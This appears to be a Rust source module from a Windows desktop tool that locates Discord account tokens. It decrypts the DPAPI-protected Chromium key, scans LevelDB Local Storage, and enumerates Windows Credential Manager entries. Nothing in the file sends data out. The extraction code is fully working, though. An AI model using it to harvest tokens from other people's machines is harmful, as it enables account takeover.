//! Local Discord token discovery.
//!
//! The Electron builds keep the logged-in token in the renderer's LevelDB
//! "Local Storage", wrapped the same way Chromium wraps cookies: a
//! `dQw4w9WgXcQ:` prefix, then base64 of `v10` + AES-256-GCM ciphertext
//! (12-byte nonce, 16-byte tag). The AES key itself is DPAPI-protected inside
//! the profile's `Local State` file.
//!
//! The native Phoenix client (and Sunbird, its plugin loader) keeps the token in
//! Windows Credential Manager instead, as a generic credential named
//! `<user id>:token.com.discord.libdiscord.storage` or the same with
//! `.integrated` and/or a `multi:` prefix. Old entries hold UTF-16LE and newer
//! `.integrated` ones UTF-8, so both encodings are tried.
//!
//! Only Windows is implemented: macOS Keychain and Linux Secret Service need
//! platform APIs that this build does not link against.

#![cfg_attr(not(windows), allow(dead_code))]

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};

/// Every Discord build uses the same Local Storage key prefix.
const VALUE_PREFIX: &str = "dQw4w9WgXcQ:";

/// Files larger than this are skipped instead of scanned.
const MAX_FILE_BYTES: u64 = 64 * 1024 * 1024;

#[derive(Clone, Debug)]
pub struct DetectedToken {
    pub label: String,
    pub token: String,
}

/// Token discovery uses DPAPI and Windows Credential Manager, so it is
/// Windows-only for now.
pub fn supported() -> bool {
    cfg!(windows)
}

/// Scans every known Discord profile and Credential Manager and returns the
/// tokens that look like real account tokens. Duplicates are dropped.
pub fn detect() -> Vec<DetectedToken> {
    #[cfg(windows)]
    {
        detect_windows()
    }
    #[cfg(not(windows))]
    {
        Vec::new()
    }
}

#[cfg(windows)]
fn detect_windows() -> Vec<DetectedToken> {
    use std::path::PathBuf;

    let mut tokens: Vec<DetectedToken> = Vec::new();

    // Native Phoenix (Sunbird) logins come first so they win when an older
    // Electron profile still holds a token for the same account.
    let label = credential_label();
    for token in credential_tokens() {
        push_token(&mut tokens, label, token);
    }

    if let Some(appdata) = std::env::var_os("APPDATA").map(PathBuf::from) {
        let profiles = [
            ("discord", "Discord"),
            ("discordptb", "Discord PTB"),
            ("discordcanary", "Discord Canary"),
        ];

        for (folder, label) in profiles {
            let profile = appdata.join(folder);
            let Some(key) = profile_key(&profile) else {
                continue;
            };
            for token in scan_profile(&profile, &key) {
                push_token(&mut tokens, label, token);
            }
        }
    }

    tokens
}

#[cfg(windows)]
fn push_token(tokens: &mut Vec<DetectedToken>, label: &str, token: String) {
    if tokens.iter().any(|existing| existing.token == token) {
        return;
    }
    tokens.push(DetectedToken {
        label: label.to_string(),
        token,
    });
}

/// Sunbird installs its launcher under `%LOCALAPPDATA%\Sunbird` and its
/// settings in `DiscordPhoenix\sunbird`. Without either, credentials belong to
/// the plain Discord Phoenix client.
#[cfg(windows)]
fn credential_label() -> &'static str {
    let Some(local) = std::env::var_os("LOCALAPPDATA").map(std::path::PathBuf::from) else {
        return "Discord Phoenix";
    };
    if local.join("Sunbird").is_dir() || local.join("DiscordPhoenix").join("sunbird").is_dir() {
        "Sunbird"
    } else {
        "Discord Phoenix"
    }
}

/// Whether a Credential Manager target holds a native Discord/Phoenix login.
/// Covers the plain name plus the `multi:` and `.integrated` variants.
fn is_discord_storage_target(target: &str) -> bool {
    const BASE: &str = "token.com.discord.libdiscord.storage";

    let lower = target.to_ascii_lowercase();
    let base = lower.strip_suffix(".integrated").unwrap_or(&lower);
    base.strip_suffix(BASE)
        .is_some_and(|prefix| prefix.is_empty() || prefix.ends_with(':'))
}

/// Decodes the token out of a Credential Manager blob. `.integrated` entries
/// store UTF-8, older ones UTF-16LE; either must look like a Discord token.
fn decode_credential_token(blob: &[u8]) -> Option<String> {
    fn clean(text: &str) -> Option<String> {
        let token =
            text.trim_matches(|ch: char| ch == '\0' || ch == '\u{feff}' || ch.is_whitespace());
        if looks_like_token(token) {
            Some(token.to_string())
        } else {
            None
        }
    }

    if let Ok(text) = std::str::from_utf8(blob) {
        if let Some(token) = clean(text) {
            return Some(token);
        }
    }
    if blob.len() % 2 == 0 {
        let units: Vec<u16> = blob
            .chunks_exact(2)
            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
            .collect();
        if let Ok(text) = String::from_utf16(&units) {
            return clean(&text);
        }
    }
    None
}

/// Reads Discord/Phoenix logins out of Windows Credential Manager.
#[cfg(windows)]
fn credential_tokens() -> Vec<String> {
    use std::ffi::c_void;

    /// `CREDENTIALW` from `wincred.h`.
    #[repr(C)]
    struct CredentialW {
        flags: u32,
        kind: u32,
        target_name: *mut u16,
        comment: *mut u16,
        last_written: [u32; 2],
        blob_size: u32,
        blob: *mut u8,
        persist: u32,
        attribute_count: u32,
        attributes: *mut c_void,
        target_alias: *mut u16,
        user_name: *mut u16,
    }

    #[link(name = "advapi32")]
    extern "system" {
        fn CredEnumerateW(
            filter: *const u16,
            flags: u32,
            count: *mut u32,
            credentials: *mut *mut *mut CredentialW,
        ) -> i32;
        fn CredFree(buffer: *mut c_void);
    }

    const CRED_TYPE_GENERIC: u32 = 1;

    let mut count = 0u32;
    let mut list: *mut *mut CredentialW = std::ptr::null_mut();
    // SAFETY: all out pointers are valid; a null filter lists every credential.
    let ok = unsafe { CredEnumerateW(std::ptr::null(), 0, &mut count, &mut list) };
    if ok == 0 || list.is_null() || count == 0 {
        return Vec::new();
    }

    let mut tokens = Vec::new();
    for index in 0..count as usize {
        // SAFETY: CredEnumerateW returned `count` entries in `list`.
        let entry = unsafe { *list.add(index) };
        if entry.is_null() {
            continue;
        }
        // SAFETY: each entry points at a CREDENTIALW owned by `list`.
        let credential = unsafe { &*entry };
        if credential.kind != CRED_TYPE_GENERIC
            || credential.target_name.is_null()
            || credential.blob.is_null()
            || credential.blob_size == 0
        {
            continue;
        }
        // SAFETY: target_name is a NUL-terminated UTF-16 string.
        let target = unsafe { wide_string(credential.target_name) };
        if !is_discord_storage_target(&target) {
            continue;
        }
        // SAFETY: blob points at blob_size bytes owned by `list`.
        let blob =
            unsafe { std::slice::from_raw_parts(credential.blob, credential.blob_size as usize) };
        if let Some(token) = decode_credential_token(blob) {
            if !tokens.contains(&token) {
                tokens.push(token);
            }
        }
    }
    // SAFETY: `list` came from CredEnumerateW and is freed once here.
    unsafe { CredFree(list.cast()) };
    tokens
}

/// Reads a NUL-terminated UTF-16 string from a Win32 pointer.
#[cfg(windows)]
unsafe fn wide_string(pointer: *const u16) -> String {
    let mut length = 0;
    // SAFETY: the caller guarantees a NUL-terminated string at `pointer`.
    while unsafe { *pointer.add(length) } != 0 {
        length += 1;
    }
    // SAFETY: `length` counts the units before the NUL terminator.
    let units = unsafe { std::slice::from_raw_parts(pointer, length) };
    String::from_utf16_lossy(units)
}

#[cfg(windows)]
fn profile_key(profile: &std::path::Path) -> Option<[u8; 32]> {
    let state = std::fs::read_to_string(profile.join("Local State")).ok()?;
    let value: serde_json::Value = serde_json::from_str(&state).ok()?;
    let encoded = value.get("os_crypt")?.get("encrypted_key")?.as_str()?;
    let raw = BASE64.decode(encoded).ok()?;
    let blob = raw.strip_prefix(b"DPAPI")?;
    let key = dpapi_unprotect(blob)?;
    key.try_into().ok()
}

#[cfg(windows)]
fn scan_profile(profile: &std::path::Path, key: &[u8; 32]) -> Vec<String> {
    let directory = profile.join("Local Storage").join("leveldb");
    let Ok(entries) = std::fs::read_dir(&directory) else {
        return Vec::new();
    };

    let mut tokens = Vec::new();
    for entry in entries.flatten() {
        let path = entry.path();
        let extension = path.extension().and_then(|value| value.to_str());
        if !matches!(extension, Some("ldb" | "log")) {
            continue;
        }
        if entry.metadata().map(|meta| meta.len()).unwrap_or(0) > MAX_FILE_BYTES {
            continue;
        }
        let Ok(bytes) = std::fs::read(&path) else {
            continue;
        };
        for payload in find_payloads(&bytes) {
            if let Some(token) = decrypt_value(key, &payload) {
                if looks_like_token(&token) && !tokens.contains(&token) {
                    tokens.push(token);
                }
            }
        }
    }
    tokens
}

/// Pulls every `<prefix><base64>` value out of a raw LevelDB record.
fn find_payloads(bytes: &[u8]) -> Vec<Vec<u8>> {
    let prefix = VALUE_PREFIX.as_bytes();
    let mut payloads = Vec::new();
    let mut index = 0;

    while index + prefix.len() < bytes.len() {
        let Some(position) = find(&bytes[index..], prefix) else {
            break;
        };
        let mut start = index + position + prefix.len();
        let mut end = start;
        while end < bytes.len() && is_base64_byte(bytes[end]) {
            end += 1;
        }
        if end > start + 40 {
            if let Ok(decoded) = BASE64.decode(&bytes[start..end]) {
                payloads.push(decoded);
            }
        }
        start = end;
        index = start.max(index + 1);
    }

    payloads
}

fn find(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack
        .windows(needle.len())
        .position(|window| window == needle)
}

fn is_base64_byte(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'=')
}

/// Decrypts one `v10` value with the profile's AES-256-GCM key.
#[cfg(windows)]
fn decrypt_value(key: &[u8; 32], payload: &[u8]) -> Option<String> {
    use aes_gcm::aead::{Aead, KeyInit};
    use aes_gcm::{Aes256Gcm, Nonce};

    let body = payload
        .strip_prefix(b"v10")
        .or_else(|| payload.strip_prefix(b"v11"))?;
    if body.len() < 12 + 16 {
        return None;
    }
    let cipher = Aes256Gcm::new_from_slice(key).ok()?;
    let nonce = Nonce::from_slice(&body[..12]);
    let plain = cipher.decrypt(nonce, &body[12..]).ok()?;
    let text = String::from_utf8(plain).ok()?;
    Some(text.trim().trim_matches('"').trim().to_string())
}

pub(crate) fn looks_like_token(value: &str) -> bool {
    value.len() >= 50
        && value.len() <= 200
        && value.chars().all(|ch| ch.is_ascii_graphic())
        && value.matches('.').count() >= 2
}

/// DPAPI `CryptUnprotectData` for the current user. Declared by hand so the
/// build does not pull in a Win32 bindings crate.
#[cfg(windows)]
fn dpapi_unprotect(data: &[u8]) -> Option<Vec<u8>> {
    #[repr(C)]
    struct Blob {
        size: u32,
        data: *mut u8,
    }

    #[link(name = "crypt32")]
    extern "system" {
        fn CryptUnprotectData(
            data_in: *const Blob,
            description: *mut *mut u16,
            entropy: *const Blob,
            reserved: *const std::ffi::c_void,
            prompt: *const std::ffi::c_void,
            flags: u32,
            data_out: *mut Blob,
        ) -> i32;
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn LocalFree(memory: *mut std::ffi::c_void) -> *mut std::ffi::c_void;
    }

    const CRYPTPROTECT_UI_FORBIDDEN: u32 = 0x1;

    let input = Blob {
        size: data.len() as u32,
        data: data.as_ptr() as *mut u8,
    };
    let mut output = Blob {
        size: 0,
        data: std::ptr::null_mut(),
    };

    let ok = unsafe {
        CryptUnprotectData(
            &input,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut output,
        )
    };
    if ok == 0 || output.data.is_null() {
        return None;
    }

    let decrypted =
        unsafe { std::slice::from_raw_parts(output.data, output.size as usize).to_vec() };
    unsafe {
        LocalFree(output.data as *mut std::ffi::c_void);
    }
    Some(decrypted)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_base64_payloads_from_raw_bytes() {
        let mut record = Vec::new();
        record.extend_from_slice(b"\x00\x01some key\x02");
        record.extend_from_slice(VALUE_PREFIX.as_bytes());
        record.extend_from_slice(
            b"djEwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
        );
        record.extend_from_slice(b"\x00\x00");
        let payloads = find_payloads(&record);
        assert_eq!(payloads.len(), 1);
        assert_eq!(&payloads[0][..3], b"v10");
    }

    #[test]
    fn rejects_short_values() {
        let mut record = Vec::new();
        record.extend_from_slice(VALUE_PREFIX.as_bytes());
        record.extend_from_slice(b"short");
        assert!(find_payloads(&record).is_empty());
    }

    #[test]
    fn token_shape_check() {
        let token = ["a".repeat(24), "b".repeat(6), "c".repeat(38)].join(".");
        assert!(looks_like_token(&token));
        assert!(!looks_like_token("hello"));
    }

    #[test]
    fn matches_phoenix_credential_targets() {
        for target in [
            "123:token.com.discord.libdiscord.storage",
            "multi:123:token.com.discord.libdiscord.storage",
            "123:token.com.discord.libdiscord.storage.integrated",
            "multi:123:token.com.discord.libdiscord.storage.integrated",
            "token.com.discord.libdiscord.storage",
        ] {
            assert!(is_discord_storage_target(target), "{target}");
        }
        for target in [
            "123:token.com.discord.libdiscord.storage.other",
            "123:mytoken.com.discord.libdiscord.storage",
            "123:other",
            "",
        ] {
            assert!(!is_discord_storage_target(target), "{target}");
        }
    }

    #[test]
    fn decodes_utf8_and_utf16_credentials() {
        let token = ["a".repeat(24), "b".repeat(6), "c".repeat(38)].join(".");
        assert_eq!(
            decode_credential_token(token.as_bytes()),
            Some(token.clone())
        );

        let mut utf16: Vec<u8> = token
            .encode_utf16()
            .flat_map(|unit| unit.to_le_bytes())
            .collect();
        assert_eq!(decode_credential_token(&utf16), Some(token.clone()));

        utf16.extend_from_slice(&[0, 0]);
        assert_eq!(decode_credential_token(&utf16), Some(token));

        assert_eq!(decode_credential_token(b"not a token"), None);
        assert_eq!(decode_credential_token(&[0xff, 0xfe, 0x00]), None);
    }
}
